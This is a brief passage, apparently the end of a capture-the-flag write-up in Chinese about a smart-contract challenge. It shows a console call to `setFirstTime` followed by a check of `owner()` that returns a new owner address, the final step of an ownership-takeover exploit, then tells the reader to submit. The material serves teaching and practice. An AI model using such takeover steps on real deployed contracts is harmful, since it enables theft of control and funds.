await contract.setFirstTime(123);
await contract.owner()
// '0xf39Fd6e51aad88F6F4ce6aB8827279cffFb92266'
```

提交即可

![](./images/23.webp)
